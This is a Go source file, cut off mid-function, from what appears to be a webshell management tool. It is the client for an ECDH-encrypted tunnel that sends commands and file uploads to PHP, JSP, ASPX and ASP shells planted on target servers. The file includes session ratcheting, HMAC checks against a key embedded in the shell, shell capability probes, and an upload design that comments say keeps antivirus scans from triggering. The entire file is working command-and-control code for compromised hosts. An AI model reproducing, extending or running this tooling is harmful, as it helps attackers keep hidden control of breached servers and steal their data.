package ecdh

import (
	"context"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"log/slog"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	"aspartame/internal/engine/proto"
	"aspartame/internal/engine/proto/tunnelsession"
	"aspartame/internal/httpx"
)

// 常量（与 Java EcdhHttpClient 对齐；测试可覆盖 Client 上的对应字段缩短时间）。
const (
	// HandshakeReadTimeout 握手读超时：bcmath 纯 PHP 环境 P-256 生成可能 30-60s+，
	// 180s 给足余量（Java HANDSHAKE_READ_TIMEOUT_MS）。
	HandshakeReadTimeout = 180 * time.Second
	// FreshRetryTimes 握手失败后的退避重试次数（仅慢环境会触发）。
	FreshRetryTimes = 1
	// StaleRetryAttempts 命令总尝试次数：首次 + 会话失效重建后重试一次。
	StaleRetryAttempts = 2
	// NonceRetryAttempts 409（nonce 重放）时同一会话换 nonce 重试次数。
	NonceRetryAttempts = 2
	// diagTTL 服务端自检探针（?aspdbg=1）每个 URL 的重跑间隔。
	diagTTL = 10 * time.Minute
	// singleUseCooldown 老 shell（单次会话）标记的冷却时间：原地升级 shell 后自愈。
	singleUseCooldown = 5 * time.Minute
	// DefaultCommandLockWait 是等待同一棘轮会话命令锁的上限；超时后快操作会换新会话。
	DefaultCommandLockWait = time.Second
	// QuickOpTimeout 是文件/数据库/信息类快操作的整体硬上限（含锁等待与重握手），
	// 防止目标端挂死时界面无限等待。终端长命令用各自的 60s 读超时。
	QuickOpTimeout = 30 * time.Second
)

// Request 是一次隧道命令的目标上下文。
type Request struct {
	URL string
	// CardName 是持久化键（store.shell_sessions 的 name 列）；内联目标可用固定串。
	CardName string
	// Language 卡片类型（大写 PHP/JSP/ASPX…）。仅 ASPX 有"Z 先 SHA-256"的特例。
	Language string
	// HMACKeyBase64 服务端 shell 内嵌的 32 字节 HMAC key（base64）。
	HMACKeyBase64 string
	Proxy         *httpx.ProxyConfig
	// Headers 卡片自定义头（Connection 会被删掉，保持 keep-alive —— Java forceKeepAlive 同款）。
	Headers map[string]string
	// Timeout 单条命令的读超时（默认 httpx.DefaultTimeout）。
	Timeout time.Duration
	// Quick 表示这是个快操作（文件/数据库/信息查询）：升级为 30s 整体硬上限，
	// 握手等待也更短。
	Quick bool
	// RotateOnBusy 表示会话被长命令占住时，允许丢弃旧会话、重握手后用新会话执行。
	// 文件/数据库/信息查询等都应为 true；终端长命令为 false（避免把用户命令顶掉）。
	RotateOnBusy bool
	// Lane 是同一卡片/URL 下的并行会话通道号（0 = 默认）。
	// 服务端壳支持多会话时，不同 lane 各自握手、互不干扰；旧壳会把会话状态写回
	// 同一个 Application 键，因此调用方必须先确认 MultiSess 再使用非 0 lane。
	Lane int
}

// Client 是 ECDH v2 客户端（按 cardName+URL 缓存会话，线程安全）。
type Client struct {
	http      *httpx.Client
	persister tunnelsession.Persister
	log       *slog.Logger

	mu            sync.Mutex
	entries       map[string]*sessionEntry
	diagDone      map[string]time.Time
	singleUseURLs map[string]time.Time
	// curves 记录每个目标实际使用的握手曲线（自检 CURVE= 行或 404 回退结果）。
	curves map[string]Curve
	// jsShells 记录自检报告 ENGINE=JScript 的目标：新版 ASP 壳用表单字段传帧
	// （ASP 原生解析）比逐字节读 body 快得多。
	jsShells map[string]bool
	// xorModes 记录自检报告 CIPHER=xor 的目标（ECDH_XOR 壳在无 openssl 时的回退）。
	xorModes map[string]bool
	// keyLens 记录自检报告的会话密钥长度：默认 32（AES-256），Java 6 无
	// Unlimited Strength JCE 时新版 JSP 壳会回退到 16（AES-128）。
	keyLens map[string]int
	// multiSess 记录自检报告 SESSIONS=multi 的目标：会话状态按 sid 分键，
	// 允许多个 lane 并存（并行上传依赖这个能力）。
	multiSess map[string]bool
	// bulk 记录自检报告 BULK=asp1 的目标：支持 U0 注册 + 原生 AES-CBC bulk POST。
	bulk map[string]bool
	// rawUpload 记录自检报告 UPLOAD=raw1 的目标：支持 U1 原生上传帧
	// （文件字节直接进帧，不经 C# 源码编译，也不做二次 base64）。
	rawUpload map[string]bool
	// rawBulk 记录自检报告 UPLOAD=raw2 的目标：支持 U2 原生分块通道
	// （随机密钥注册后，原始 AES-CBC+HMAC 密文直接 POST，壳端走 .NET 原生实现）。
	rawBulk map[string]bool
	// rawBulk4 记录自检报告 UPLOAD=raw4 的目标：支持 U4 随机偏移直写
	// （多 lane 直接写同一个文件的不同区间，省掉"部件 + 合并"的 3 倍磁盘 IO）。
	rawBulk4 map[string]bool
	// rawBulk3 记录自检报告 UPLOAD=raw3 的目标：U2 通道 + U3 收尾帧。
	// 壳端在块间保持 FileStream 打开（避免每块开关触发杀软扫描），
	// 合并/校验前必须用 U3 帧显式关闭并注销 token。
	rawBulk3 map[string]bool

	// 测试注入点（生产用默认值）。
	now            func() time.Time
	handshakeTout  time.Duration
	retryBackoff   time.Duration
	freshRetry     int
	staleRetries   int
	nonceRetries   int
	diagTTL        time.Duration
	singleCooldown time.Duration
	lockWait       time.Duration
}

type sessionEntry struct {
	mu   sync.Mutex
	sess *Session
}

// New 创建客户端。httpClient 为 nil 时新建；persister 为 nil 时纯内存。
func New(httpClient *httpx.Client, persister tunnelsession.Persister) *Client {
	if httpClient == nil {
		httpClient = httpx.New()
	}
	return &Client{
		http:           httpClient,
		persister:      persister,
		log:            slog.Default().With("proto", "ecdh"),
		entries:        map[string]*sessionEntry{},
		diagDone:       map[string]time.Time{},
		singleUseURLs:  map[string]time.Time{},
		curves:         map[string]Curve{},
		jsShells:       map[string]bool{},
		xorModes:       map[string]bool{},
		keyLens:        map[string]int{},
		multiSess:      map[string]bool{},
		bulk:           map[string]bool{},
		rawUpload:      map[string]bool{},
		rawBulk:        map[string]bool{},
		rawBulk3:       map[string]bool{},
		rawBulk4:       map[string]bool{},
		now:            time.Now,
		handshakeTout:  HandshakeReadTimeout,
		retryBackoff:   10 * time.Second,
		freshRetry:     FreshRetryTimes,
		staleRetries:   StaleRetryAttempts,
		nonceRetries:   NonceRetryAttempts,
		diagTTL:        diagTTL,
		singleCooldown: singleUseCooldown,
		lockWait:       DefaultCommandLockWait,
	}
}

// staleSessionError 是"会话失效（重建可解）"的内部信号，不对外暴露类型。
type staleSessionError struct{ reason string }

func (e *staleSessionError) Error() string { return e.reason }

// nonceRetryError 是"服务端拒绝重复 nonce（409）"的内部信号：同会话换 nonce 重发。
type nonceRetryError struct{ reason string }

func (e *nonceRetryError) Error() string { return e.reason }

// sessionBusyError 表示同一棘轮会话的上一条命令还没结束，等待锁超时。
type sessionBusyError struct {
	sess *Session
	wait time.Duration
}

func (e *sessionBusyError) Error() string {
	return fmt.Sprintf("目标正在执行上一条命令（等待 %s 仍未空闲）", e.wait)
}

// unknownShellError 表示对端 404，即不认识当前握手帧（升级前上传的旧 ASP 壳）。
// 只有它允许握手层换曲线重试一次。
type unknownShellError struct{ status int }

func (e *unknownShellError) Error() string {
	return fmt.Sprintf("对端返回 HTTP %d（不认识该握手帧）", e.status)
}

// SendCommand 执行一次加密往返（自动握手/复用/440 重试/409 换 nonce）。
func (c *Client) SendCommand(ctx context.Context, req Request, plain []byte) (string, error) {
	if req.Quick {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, QuickOpTimeout)
		defer cancel()
	}
	// 已经取消（用户点了停止 / 上层请求断开）就不要握手、不要发帧：
	// 否则失败日志和一次注定取消的握手会掩盖真正的取消原因。
	if err := ctx.Err(); err != nil {
		return "", err
	}
	// 与 Java EcdhShellDriver.sendCommand 对齐：debug 级别输出载荷长度和 base64 预览，
	// 便于判断目标收到的是命令、JSP class 还是 Agent 上传包。
	c.log.Debug("ECDH 发送命令", "card", req.CardName, "url", req.URL,
		"plainLen", len(plain), "preview", Preview(base64.StdEncoding.EncodeToString(plain), 120))
	var last error
	busyRetried := false
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if err := ctx.Err(); err != nil {
			return "", err
		}
		out, err := c.sendCommandOnce(ctx, req, plain)
		if err == nil {
			return out, nil
		}
		var busy *sessionBusyError
		if errors.As(err, &busy) {
			// 快操作（文件/数据库/信息）不陪长命令一起卡：丢弃被占用的旧会话，
			// 重新握手后用新会话执行。旧命令的结果由它自己的请求负责，不会污染新会话。
			if req.RotateOnBusy && !busyRetried && busy.sess != nil {
				c.log.Info("ECDH 会话忙，切换新会话", "url", req.URL, "sid", busy.sess.SIDHex(),
					"wait", busy.wait)
				c.invalidateSession(ctx, req, busy.sess)
				last = busy
				busyRetried = true
				continue
			}
			c.log.Info("ECDH 会话忙，拒绝命令", "url", req.URL, "wait", busy.wait)
			return "", busy
		}
		var stale *staleSessionError
		if !errors.As(err, &stale) {
			return "", err
		}
		last = err
		c.log.Info("ECDH 会话失效，重建后重试", "url", req.URL, "attempt", attempt,
			"max", c.staleRetries, "reason", stale.reason)
		c.invalidate(ctx, req)
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("ECDH 命令失败（已尝试 %d 次）: %w", c.staleRetries, last)
}

// Invalidate 主动淘汰某目标的缓存会话（登出/删卡片/换密钥后调用）。
func (c *Client) Invalidate(ctx context.Context, req Request) { c.invalidate(ctx, req) }

// ---- 内部：一次命令往返 ----

func (c *Client) sendCommandOnce(ctx context.Context, req Request, plain []byte) (string, error) {
	sess, err := c.getOrCreate(ctx, req)
	if err != nil {
		return "", err
	}
	// 同一会话内换 nonce 重试（409 专用；不换会话、不重握手）。
	var lastNonce error
	for nonceAttempt := 1; nonceAttempt <= 1+c.nonceRetries; nonceAttempt++ {
		out, err := c.sendCommandFrame(ctx, req, sess, plain)
		if err == nil {
			return out, nil
		}
		var nonce *nonceRetryError
		if !errors.As(err, &nonce) {
			return "", err
		}
		lastNonce = err
		c.log.Info("ECDH nonce 重放（409），同一会话换 nonce 重试", "url", req.URL,
			"attempt", nonceAttempt, "sid", sess.SIDHex())
	}
	return "", lastNonce
}

func (c *Client) sendCommandFrame(ctx context.Context, req Request, sess *Session, plain []byte) (string, error) {
	// 棘轮会话一条命令换一把钥，C0/C1 往返必须串行，否则并发请求会抢同一把钥。
	// 但不能无限等：上一条命令卡住时（如 calc / 慢盘 dir），文件管理等快操作
	// 需要在 lockWait 后拿回控制权，由 SendCommand 换新会话。
	if sess.Ratchet() {
		if !sess.LockCommandsContext(ctx, c.lockWait) {
			return "", &sessionBusyError{sess: sess, wait: c.lockWait}
		}
		defer sess.UnlockCommands()
	}
	sidBytes, err := Unhex(sess.SIDHex())
	if err != nil {
		return "", fmt.Errorf("会话 ID 非法: %w", err)
	}
	useNo := sess.AcquireUse()

	nonce, err := RandomBytes(GCMNonceLen)
	if err != nil {
		return "", err
	}
	var ct []byte
	if c.useXOR(c.baseKey(req)) {
		ct = XORSeal(sess.Key(), nonce, sidBytes, plain)
	} else {
		ct, err = AESGCMEncrypt(sess.Key(), nonce, sidBytes, plain)
		if err != nil {
			return "", err
		}
	}
	body, ctype := c.encodeFrame(req, CmdRequestFrame(sess.SIDHex(), nonce, ct))
	c.log.Debug("ECDH 命令帧", "url", req.URL, "sid", sess.SIDHex(), "use", useNo,
		"ctLen", len(ct), "frameLen", len(body), "ctype", ctype)

	start := time.Now()
	resp := c.post(ctx, req, body, ctype, c.commandTimeout(req))
	c.log.Debug("ECDH 命令 HTTP 完成", "url", req.URL, "status", resp.Status,
		"cost", time.Since(start).Round(time.Millisecond), "bodyLen", len(resp.Raw))
	if resp.Error != "" {
		// 读超时/连接中断后该会话的密钥是否轮换未知，留着只会让下一条命令
		// 多绕一圈 440；直接丢弃，下条命令重新握手。
		c.invalidateSession(ctx, req, sess)
		return "", fmt.Errorf("ECDH 命令超时或连接中断: %s", resp.Error)
	}
	if !resp.OK() {
		reason := explainServerError(resp)
		c.log.Info("ECDH 命令被服务端拒绝", "url", req.URL, "status", resp.Status,
			"bodyLen", len(resp.Raw), "reason", reason)
		c.log.Debug("ECDH 命令失败响应", "url", req.URL,
			"body", resp.BodyPreview(300), "err", resp.Error)
		if resp.Status == 409 {
			return "", &nonceRetryError{reason: reason}
		}
		if resp.Status == 440 || strings.Contains(reason, "会话已过期") {
			// 老 shell 单次即焚：首条 C0 必成功，只有第二条（useNo==2）才 440。
			// 首条就 440 说明是目录不可写/负载分流等，不能标记单次。
			if useNo == 2 && !sess.IsSingleUse() && !sess.Ratchet() {
				sess.MarkSingleUse()
				c.markSingleUse(c.baseKey(req))
				c.log.Info("ECDH 对端疑似老 shell（单次会话），此后不再复用", "url", req.URL)
			}
			return "", &staleSessionError{reason: reason}
		}
		return "", fmt.Errorf("ECDH 命令失败: %s", reason)
	}
	if resp.Error != "" {
		return "", errors.New(resp.Error)
	}

	frame, err := UnwrapFrame(resp.Body, MagicC1, MinC1Frame)
	if err != nil {
		return "", fmt.Errorf("ECDH 命令响应解析失败: %w", err)
	}
	if len(frame) < MinC1Frame {
		return "", fmt.Errorf("ECDH 命令响应帧过短：%d 字节", len(frame))
	}
	rnonce := frame[2 : 2+GCMNonceLen]
	rct := frame[2+GCMNonceLen:]

	var plainOut []byte
	if c.useXOR(c.baseKey(req)) {
		plainOut, err = XOROpen(sess.Key(), rnonce, sidBytes, rct)
	} else {
		plainOut, err = AESGCMDecrypt(sess.Key(), rnonce, sidBytes, rct)
	}
	if err != nil {
		// 会话被服务端 TTL 回收 / 双方密钥不一致：交给上层重建会话再试一次。
		return "", &staleSessionError{reason: "会话解密失败(" + err.Error() + ")"}
	}

	if sess.Ratchet() {
		return c.finishRatchet(ctx, req, sess, sidBytes, rnonce, plainOut)
	}

	keyB64 := strings.TrimSpace(req.HMACKeyBase64)
	if keyB64 == "" {
		c.afterSuccess(ctx, req, sess)
		return string(plainOut), nil
	}
	if len(plainOut) < HMACTagLen {
		return "", fmt.Errorf("响应太短，缺少 HMAC tag（%d 字节）", len(plainOut))
	}
	dataPart := plainOut[:len(plainOut)-HMACTagLen]
	tagPart := plainOut[len(plainOut)-HMACTagLen:]

	hmacKey, err := base64.StdEncoding.DecodeString(keyB64)
	if err != nil {
		return "", fmt.Errorf("HMAC key 不是合法 base64: %w", err)
	}
	concat := make([]byte, 0, len(sidBytes)+len(dataPart))
	concat = append(concat, sidBytes...)
	concat = append(concat, dataPart...)
	expected := HMACSHA256(hmacKey, concat)
	if !ConstantTimeEq(expected, tagPart) {
		c.invalidate(ctx, req)
		return "", errors.New("响应 HMAC 校验失败: 客户端 HMAC key 与服务端 shell 内嵌的 key 不一致" +
			"（换过 shell 后请更新卡片的 ECDH HMAC key）")
	}
	c.afterSuccess(ctx, req, sess)
	return string(dataPart), nil
}

// finishRatchet 解析 ASP v2.6 的 C1 尾部：output || auth_tag(32) || next_key(32)。
// 调用方已持有 sess.LockCommands（sendCommandFrame 的 defer），轮换旧钥是安全的。
func (c *Client) finishRatchet(ctx context.Context, req Request, sess *Session,
	sidBytes, rnonce, plainOut []byte) (string, error) {
	const tail = HMACTagLen + SymmKeyLen
	if len(plainOut) < tail {
		return "", fmt.Errorf("棘轮响应过短：%d 字节（至少 %d）", len(plainOut), tail)
	}
	n := len(plainOut)
	dataPart := plainOut[:n-tail]
	tagPart := plainOut[n-tail : n-SymmKeyLen]
	nextKey := plainOut[n-SymmKeyLen:]

	if keyB64 := strings.TrimSpace(req.HMACKeyBase64); keyB64 != "" {
		hmacKey, err := base64.StdEncoding.DecodeString(keyB64)
		if err != nil {
			return "", fmt.Errorf("HMAC key 不是合法 base64: %w", err)
		}
		concat := make([]byte, 0, len(sidBytes)+len(rnonce)+SymmKeyLen)
		concat = append(concat, sidBytes...)
		concat = append(concat, rnonce...)
		concat = append(concat, nextKey...)
		if !ConstantTimeEq(HMACSHA256(hmacKey, concat), tagPart) {
			c.invalidate(ctx, req)
			return "", errors.New("响应 HMAC 校验失败: 客户端 HMAC key 与服务端 shell 内嵌的 key 不一致" +
				"（换过 shell 后请更新卡片的 ECDH HMAC key）")
		}
	}

	nk := make([]byte, SymmKeyLen)
	copy(nk, nextKey)
	for i := n - SymmKeyLen; i < n; i++ {
		plainOut[i] = 0
	}
	if !sess.Rotate(nk) {
		return "", errors.New("服务端返回的下一把会话密钥长度非法")
	}
	c.afterSuccess(ctx, req, sess)
	return string(dataPart), nil
}

// afterSuccess 记录滑动窗口并按需落盘（best-effort，失败只记 debug 日志）。
// 棘轮会话不落盘：SQLite/WAL 里的旧钥会让"旧抓包不可解"失效，重启重握即可。
func (c *Client) afterSuccess(ctx context.Context, req Request, sess *Session) {
	sess.Touch()
	// 并行 lane 的会话与默认通道共用一条持久化记录，只有 lane 0 负责落盘。
	if c.persister == nil || sess.Ratchet() || req.Lane != 0 {
		return
	}
	err := c.persister.Save(ctx, req.CardName, tunnelsession.ProtoECDH, sess.SIDHex(),
		sess.Uses(), time.Now(), base64.StdEncoding.EncodeToString(sess.Key()))
	if err != nil {
		c.log.Debug("会话落盘失败（忽略）", "err", err)
	}
}

// ---- 会话管理 ----

// baseKey 标识一个目标壳（互斥能力/自检/单次会话都按它缓存）。
func (c *Client) baseKey(req Request) string { return req.CardName + "\x00" + req.URL }

// entryKey 标识一条会话通道：同一目标可以有多个 lane 并行会话。
func (c *Client) entryKey(req Request) string {
	return c.baseKey(req) + "\x00" + strconv.Itoa(req.Lane)
}

func (c *Client) entry(key string) *sessionEntry {
	c.mu.Lock()
	defer c.mu.Unlock()
	e := c.entries[key]
	if e == nil {
		e = &sessionEntry{}
		c.entries[key] = e
	}
	return e
}

func (c *Client) getOrCreate(ctx context.Context, req Request) (*Session, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	key := c.entryKey(req)
	e := c.entry(key)

	base := c.baseKey(req)
	single := c.isSingleUse(base)
	if sess := e.snapshot(); sess != nil && sess.Reusable() && !single {
		c.log.Debug("ECDH 复用缓存会话", "url", req.URL, "sid", sess.SIDHex(), "uses", sess.Uses())
		return sess, nil
	}

	// 单飞：同一（卡片, URL）并发命令只发一个 HS，其余等结果。
	// 握手锁也不能无限等，否则一个慢握手会把所有文件/数据库操作一起拖住。
	hsWait := 30 * time.Second
	if req.Quick {
		hsWait = 10 * time.Second
	}
	if !proto.LockContext(ctx, &e.mu, hsWait) {
		return nil, fmt.Errorf("目标正在握手（等待 %s 未完成），请稍后重试", hsWait)
	}
	defer e.mu.Unlock()
	if sess := e.sess; sess != nil && sess.Reusable() && !c.isSingleUse(base) {
		return sess, nil
	}

	// 先自检（拿 CIPHER=aes/xor），再决定是否还原/复用会话。
	if err := c.runDiagOnce(ctx, req); err != nil {
		return nil, err
	}

	// 进程重启后从 store 还原（240s TTL 内有效）。
	if sess := c.restore(ctx, req); sess != nil && sess.Reusable() {
		c.log.Info("复用持久化会话", "url", req.URL, "sid", sess.SIDHex(), "uses", sess.Uses())
		e.sess = sess
		return sess, nil
	}

	sess, err := c.handshake(ctx, req)
	if err != nil {
		return nil, err
	}
	if c.isSingleUse(base) {
		sess.MarkSingleUse()
		c.log.Info("ECDH 老 shell 单次会话，不缓存", "sid", sess.SIDHex())
	} else {
		e.sess = sess
	}
	return sess, nil
}

// snapshot 取当前会话（无锁读引用——Session 内部状态全为原子量，摘除不影响在途使用者）。
func (e *sessionEntry) snapshot() *Session {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.sess
}

func (c *Client) restore(ctx context.Context, req Request) *Session {
	if c.persister == nil || req.CardName == "" || req.Lane != 0 {
		return nil
	}
	st, err := c.persister.Load(ctx, req.CardName, tunnelsession.ProtoECDH)
	if err != nil || st == nil {
		return nil
	}
	key, err := base64.StdEncoding.DecodeString(st.SecretB64)
	if err != nil || !ValidSymmKeyLen(len(key)) || len(st.SID) != SessionIDLen*2 {
		return nil
	}
	if _, err := Unhex(st.SID); err != nil {
		return nil
	}
	return NewSession(st.SID, key, st.Uses, st.LastSeen)
}

func (c *Client) invalidate(ctx context.Context, req Request) {
	key := c.entryKey(req)
	c.mu.Lock()
	e := c.entries[key]
	delete(c.entries, key)
	c.mu.Unlock()
	if e != nil {
		e.mu.Lock()
		e.sess = nil
		e.mu.Unlock()
	}
	if c.persister != nil && req.CardName != "" && req.Lane == 0 {
		if err := c.persister.Delete(context.WithoutCancel(ctx), req.CardName, tunnelsession.ProtoECDH); err != nil {
			c.log.Debug("删除持久化会话失败（忽略）", "err", err)
		}
	}
}

// invalidateSession 只淘汰指定会话：并发命令可能已经换上了新会话，不能误删。
func (c *Client) invalidateSession(ctx context.Context, req Request, sess *Session) {
	key := c.entryKey(req)
	c.mu.Lock()
	e := c.entries[key]
	c.mu.Unlock()
	removed := false
	if e != nil {
		e.mu.Lock()
		if e.sess == sess {
			e.sess = nil
			removed = true
		}
		e.mu.Unlock()
	}
	if removed && c.persister != nil && req.CardName != "" && req.Lane == 0 {
		if err := c.persister.Delete(context.WithoutCancel(ctx), req.CardName, tunnelsession.ProtoECDH); err != nil {
			c.log.Debug("删除持久化会话失败（忽略）", "err", err)
		}
	}
}

func (c *Client) isSingleUse(key string) bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	at, ok := c.singleUseURLs[key]
	if !ok {
		return false
	}
	if time.Since(at) > c.singleCooldown {
		delete(c.singleUseURLs, key)
		return false
	}
	return true
}

func (c *Client) markSingleUse(key string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.singleUseURLs[key] = time.Now()
}

// ---- 握手 ----

func (c *Client) handshake(ctx context.Context, req Request) (*Session, error) {
	candidates := c.curveCandidates(req)
	var lastErr error
	for i, curve := range candidates {
		sess, err := c.handshakeCurve(ctx, req, curve)
		if err == nil {
			c.setCurve(c.baseKey(req), curve)
			return sess, nil
		}
		lastErr = err
		var unknown *unknownShellError
		if !errors.As(err, &unknown) || i == len(candidates)-1 {
			return nil, err
		}
		next := candidates[i+1]
		c.log.Info("ECDH 对端不认识握手帧，换曲线重试", "url", req.URL,
			"from", curve.String(), "to", next.String(), "status", unknown.status)
		c.setCurve(c.baseKey(req), next)
	}
	return nil, lastErr
}

// handshakeCurve 用指定曲线完成一次握手（含 freshRetry 重试）。
func (c *Client) handshakeCurve(ctx context.Context, req Request, curve Curve) (*Session, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	priv, err := GenerateEphemeralFor(curve)
	if err != nil {
		return nil, err
	}
	pkC := EncodePub(priv.PublicKey())
	body, ctype := c.encodeFrame(req, HSRequestFrameFor(curve, pkC))

	c.log.Debug("ECDH 握手开始", "card", req.CardName, "url", req.URL, "language", req.Language,
		"curve", curve.String(), "bodyLen", len(body), "ctype", ctype, "maxAttempts", c.freshRetry+1)
	start := time.Now()
	var resp *httpx.Response
	unknownShell := false
	for attempt := 0; attempt <= c.freshRetry; attempt++ {
		if attempt > 0 {
			select {
			case <-ctx.Done():
				return nil, fmt.Errorf("握手已取消: %w", ctx.Err())
			case <-time.After(c.retryBackoff * time.Duration(attempt)):
			}
		}
		attemptStart := time.Now()
		resp = c.post(ctx, req, body, ctype, c.handshakeTout)
		attemptCost := time.Since(attemptStart)
		if resp.OK() {
			break
		}
		// 旧壳不认识这个 magic：404，或 edReject 退化成 500 "session expired"。
		if resp.Status == http.StatusNotFound ||
			(resp.Status == http.StatusInternalServerError && strings.Contains(resp.Body, "session expired")) {
			unknownShell = true
			break
		}
		backoff := time.Duration(0)
		if attempt < c.freshRetry {
			backoff = c.retryBackoff * time.Duration(attempt+1)
		}
		c.log.Info("ECDH 握手 HTTP 失败", "url", req.URL, "attempt", attempt+1,
			"maxAttempts", c.freshRetry+1, "status", resp.Status,
			"cost", attemptCost.Round(time.Millisecond), "bodyLen", len(resp.Raw),
			"backoff", backoff, "body", errLogBody(resp), "err", resp.Error)
	}
	cost := time.Since(start)
	c.log.Debug("ECDH 握手 HTTP 完成", "url", req.URL, "status", resp.Status,
		"cost", cost.Round(time.Millisecond), "bodyLen", len(resp.Raw))

	if !resp.OK() {
		if unknownShell {
			return nil, &unknownShellError{status: resp.Status}
		}
		reason := resp.Error
		if reason == "" {
			reason = explainServerError(resp)
		}
		c.log.Info("ECDH 握手失败", "url", req.URL, "status", resp.Status,
			"cost", cost.Round(time.Millisecond), "bodyLen", len(resp.Raw), "reason", reason)
		return nil, fmt.Errorf("ECDH 握手失败: %s", reason)
	}

	frame, err := UnwrapFrame(resp.Body, MagicOK, curve.MinOKFrame())
	if err != nil {
		return nil, fmt.Errorf("ECDH 握手响应解析失败: %w", err)
	}
	pubLen := curve.PubLen()
	pkS := frame[2 : 2+pubLen]
	sidOff := 2 + pubLen
	sidHex := string(frame[sidOff : sidOff+SessionIDLen*2])
	nonce := frame[sidOff+SessionIDLen*2 : sidOff+SessionIDLen*2+GCMNonceLen]
	ct := frame[sidOff+SessionIDLen*2+GCMNonceLen:]

	serverPub, err := DecodePubFor(curve, pkS)
	if err != nil {
		return nil, err
	}
	z, err := ECDH(priv, serverPub)
	if err != nil {
		return nil, err
	}
	// ASPX 的 .NET Framework ECDiffieHellmanCng 默认先对原始共享秘密做 SHA-256 KDF；
	// 对齐该服务端变体后再进入跨语言统一的 HKDF。JSP/PHP 使用原始 Z。
	isASPX := strings.EqualFold(req.Language, "ASPX")
	zRaw := z
	if isASPX {
		z = SHA256(zRaw)
	}
	sidBytes, err := Unhex(sidHex)
	if err != nil || len(sidBytes) != SessionIDLen {
		return nil, fmt.Errorf("服务端返回的 sid 非法: %q", sidHex)
	}
	K, err := HKDF(z, sidBytes, HKDFInfo, c.keyLenFor(req))
	if err != nil {
		return nil, err
	}
	for i := range zRaw {
		zRaw[i] = 0
	}
	if isASPX {
		for i := range z {
			z[i] = 0
		}
	}
	var ack []byte
	if c.useXOR(c.baseKey(req)) {
		ack, err = XOROpen(K, nonce, sidBytes, ct)
	} else {
		ack, err = AESGCMDecrypt(K, nonce, sidBytes, ct)
	}
	if err != nil {
		return nil, fmt.Errorf("握手校验失败（会话密钥与服务端不一致）: %w", err)
	}
	ratchet := string(ack) == AckRatchet
	if !ratchet && string(ack) != "OK" {
		return nil, fmt.Errorf("服务端握手 ack 不是 OK/OK2: %q", Preview(string(ack), 40))
	}

	sess := NewSession(sidHex, K, 0, time.Now())
	sess.SetRatchet(ratchet)
	c.log.Info("ECDH 握手成功", "card", req.CardName, "url", req.URL, "sid", sidHex,
		"ratchet", ratchet, "cost", cost.Round(time.Millisecond))
	if c.persister != nil && req.CardName != "" && req.Lane == 0 {
		if ratchet {
			// 棘轮会话只驻内存；顺手删掉旧版本可能留下的明文密钥记录。
			if err := c.persister.Delete(context.WithoutCancel(ctx), req.CardName, tunnelsession.ProtoECDH); err != nil {
				c.log.Debug("清理旧持久化会话失败（忽略）", "err", err)
			}
		} else if err := c.persister.Save(ctx, req.CardName, tunnelsession.ProtoECDH, sidHex, 0,
			time.Now(), base64.StdEncoding.EncodeToString(K)); err != nil {
			c.log.Debug("新会话落盘失败（忽略）", "err", err)
		}
	}
	return sess, nil
}

// ---- HTTP ----

// postHeaders 复制卡片自定义头并强制 keep-alive（删掉用户配的 Connection；§8.3/Java forceKeepAlive）。
func postHeaders(req Request) map[string]string {
	headers := make(map[string]string, len(req.Headers))
	for k, v := range req.Headers {
		if strings.EqualFold(k, "Connection") {
			continue
		}
		headers[k] = v
	}
	return headers
}

func (c *Client) post(ctx context.Context, req Request, body, contentType string, timeout time.Duration) *httpx.Response {
	if timeout <= 0 {
		timeout = httpx.DefaultTimeout
	}
	if contentType == "" {
		contentType = "application/octet-stream"
	}
	return c.http.PostRawBytes(ctx, req.URL, []byte(body), "", httpx.Options{
		Headers:         postHeaders(req),
		ProtocolHeaders: map[string]string{"Content-Type": contentType},
		Proxy:           req.Proxy,
		RequestCharset:  "UTF-8",
		ResponseCharset: "UTF-8",
		ReadTimeout:     timeout,
	})
}

// encodeFrame 按目标壳的方言编码请求帧：JScript 壳用表单字段（ASP 原生解析），
// 其余（PHP/JSP/ASPX/旧 ASP）保持裸 base64 body。
func (c *Client) encodeFrame(req Request, frame []byte) (body, contentType string) {
	b64 := B64(frame)
	if c.useForm(req) {
		return "d=" + url.QueryEscape(b64), "application/x-www-form-urlencoded"
	}
	return b64, "application/octet-stream"
}

func (c *Client) useForm(req Request) bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.jsShells[c.baseKey(req)]
}

func (c *Client) commandTimeout(req Request) time.Duration {
	if req.Timeout <= 0 {
		return httpx.DefaultTimeout
	}
	return req.Timeout
}

// ---- 服务端诊断探针（?aspdbg=1，每个 URL 每 10 分钟一次）----

func (c *Client) runDiagOnce(ctx context.Context, req Request) error {
	if strings.Contains(req.URL, "?") || req.URL == "" {
		return nil
	}
	key := c.baseKey(req)
	c.mu.Lock()
	at, ok := c.diagDone[key]
	if ok && time.Since(at) < c.diagTTL {
		c.mu.Unlock()
		return nil
	}
	c.diagDone[key] = time.Now()
	c.mu.Unlock()

	diagURL := req.URL + "?aspdbg=1"
	if keyB64 := strings.TrimSpace(req.HMACKeyBase64); keyB64 != "" {
		if key, err := base64.StdEncoding.DecodeString(keyB64); err == nil && len(key) == SymmKeyLen {
			// 新壳的 aspdbg 需要 HMAC 派生口令；旧壳忽略该参数。
			diagURL += "&k=" + hex.EncodeToString(HMACSHA256(key, []byte("aspdbg")))
		}
	}
	resp := c.http.Get(ctx, diagURL, httpx.Options{
		Headers:     postHeaders(req),
		Proxy:       req.Proxy,
		ReadTimeout: httpx.DefaultTimeout,
	})
	body := strings.TrimSpace(resp.Body)
	if resp.OK() {
		for _, line := range strings.Split(body, "\n") {
			c.log.Debug("ECDH 服务端自检", "line", strings.TrimRight(line, "\r"))
		}
		xor := strings.Contains(body, "CIPHER=xor")
		known := xor || strings.Contains(body, "CIPHER=openssl")
		if known {
			c.mu.Lock()
			c.xorModes[key] = xor
			c.mu.Unlock()
		}
		// CURVE= 只在 ASP/PHP 新壳里出现：新壳 x25519，旧壳 secp256r1。
		if strings.Contains(body, "CURVE=x25519") {
